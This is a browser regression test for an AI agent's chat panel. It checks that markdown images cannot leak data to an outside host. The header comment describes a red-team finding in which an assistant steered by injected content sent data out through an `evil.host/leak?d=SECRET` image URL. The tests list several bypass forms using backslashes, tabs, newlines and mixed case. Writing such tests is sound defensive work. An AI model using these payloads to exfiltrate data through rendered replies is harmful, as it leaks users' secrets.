import assert from 'node:assert/strict';
import { spawn, spawnSync, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import type { Browser } from 'playwright-core';
import { agentPorts, freePort, tmpDir } from '../harness.ts';

// Red team, 0.4.11 (redteam-0411, finding M1): the chat's remote-image block was textual. web/app/dom.js let any
// href that starts with one "/" through, so `![a](/\evil.host/leak?d=SECRET)` became <img src="/\evil.host/…">,
// which the browser reads as "//evil.host/…" (a backslash is a slash in special URLs): the assistant's reply,
// steered by injected content, sent data out on render with no click. The same goes for tabs and newlines inside
// the URL (the URL parser drops them), mixed case and whitespace. Now the href is parsed as the browser parses it
// and only this origin (or data:image / blob:) is loaded; the panel's CSP also has img-src 'self' data: blob:.
// A "remote" server on another port counts every hit. Skips when there is no Chromium.

const REPO = path.resolve(import.meta.dirname, '..', '..');
const CHROME = [process.env.CHROMIUM_PATH, '/usr/local/bin/chromium'].find((p) => p && fs.existsSync(p));
const skip = CHROME ? false : 'needs Chromium (CHROMIUM_PATH)';
const HOME = tmpDir('upa-chatimg-');
const PORT = await freePort(2);
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = 'chatimg-test-token';
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64');

let server: ChildProcess;
let browser: Browser;
const hits: string[] = [];
const remote = http.createServer((req, res) => {
  hits.push(req.url ?? '');
  res.writeHead(200, { 'content-type': 'image/png', 'access-control-allow-origin': '*' }).end(PNG);
});
let HOSTPORT = '';

const agent = async (verb: string, args: unknown) => {
  const r = await fetch(`${BASE}/api/agent/${verb}`, { method: 'POST', headers: { authorization: `Bearer ${TOKEN}`, 'content-type': 'application/json' }, body: JSON.stringify(args) });
  return (await r.json()) as any;
};

before(async () => {
  if (skip) return;
  await new Promise<void>((r) => remote.listen(0, '127.0.0.1', r));
  HOSTPORT = `127.0.0.1:${(remote.address() as AddressInfo).port}`;
  fs.mkdirSync(path.join(HOME, 'state'), { recursive: true });
  fs.writeFileSync(path.join(HOME, 'state', 'state.json'), JSON.stringify({ sessions: { master: { sessionId: '00000000-0000-4000-8000-000000000000', token: TOKEN, configHash: null, turn: null } } }));
  server = spawn('node', [path.join(REPO, 'server', 'main.ts')], {
    env: { ...process.env, UPA_HOME: HOME, ...agentPorts(PORT), UPA_NO_AGENTS: '1', UPA_PASSWORD: '', UPA_TMUX_SOCKET: `upa-chatimg-${PORT}`, UPA_TOOLS: 'none' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  await new Promise<void>((resolve, reject) => {
    server.stdout!.on('data', (d) => String(d).includes('upa: http') && resolve());
    server.on('exit', (c) => reject(new Error(`server exited ${c}`)));
  });
  const { chromium } = await import('playwright-core');
  browser = await chromium.launch({ executablePath: CHROME });
});

after(async () => {
  await browser?.close().catch(() => {});
  server?.kill();
  remote.close();
  spawnSync('tmux', ['-L', `upa-chatimg-${PORT}`, 'kill-server']);
});

describe('M1: a remote image in chat is never loaded, however its URL is written', { skip }, () => {
  test('backslash, protocol-relative, tab, mixed-case and whitespace forms: no request leaves', async () => {
    const H = HOSTPORT;
    const forms = [
      `/\\${H}/a1?d=SECRET`, // the reported one
      `\\\\${H}/a2?d=SECRET`,
      `\\/${H}/a3?d=SECRET`,
      `/%09/${H}/a4?d=SECRET`, // stays a path (percent-encoded tab): allowed, but only this origin
      `HtTp://${H}/a5?d=SECRET`,
      `<  //${H}/a6?d=SECRET>`,
      `<\t/\\${H}/a7?d=SECRET>`,
    ];
    const text = forms.map((f, i) => `![x${i}](${f})`).join(' ') + ` and a local one ![ok](data:image/png;base64,${PNG.toString('base64')})`;
    hits.length = 0;
    await agent('say', { text });
    const page = await browser.newPage();
    const res = await page.goto(BASE);
    await page.waitForSelector('.blocked-img', { timeout: 15_000 });
    await page.waitForTimeout(800);
    const imgs = await page.$$eval('img', (els) => els.map((e) => e.getAttribute('src') ?? ''));
    await page.close();
    assert.deepEqual(hits, [], `requests reached the remote server: ${hits.join(', ')}; <img> srcs: ${imgs.filter((s) => !s.startsWith('data:')).join(' | ')}`);
    assert.ok(imgs.some((s) => s.startsWith('data:image/png')), 'the data: image is still shown');
    assert.match(res?.headers()['content-security-policy'] ?? '', /img-src 'self' data: blob:/, 'the panel CSP limits images');
  });

  test('a newline inside the URL (dropped by the URL parser) is no way around it', async () => {
    hits.length = 0;
    await agent('say', { text: `![nl](</\n\\${HOSTPORT}/nl?d=SECRET>) ![nl2](/\\\n${HOSTPORT}/nl2?d=SECRET)` });
    const page = await browser.newPage();
    await page.goto(BASE);
    await page.waitForFunction(() => document.body.innerText.includes('nl'), null, { timeout: 15_000 }).catch(() => {});
    await page.waitForTimeout(800);
    await page.close();
    assert.deepEqual(hits.filter((h) => h.startsWith('/nl')), []);
  });
});
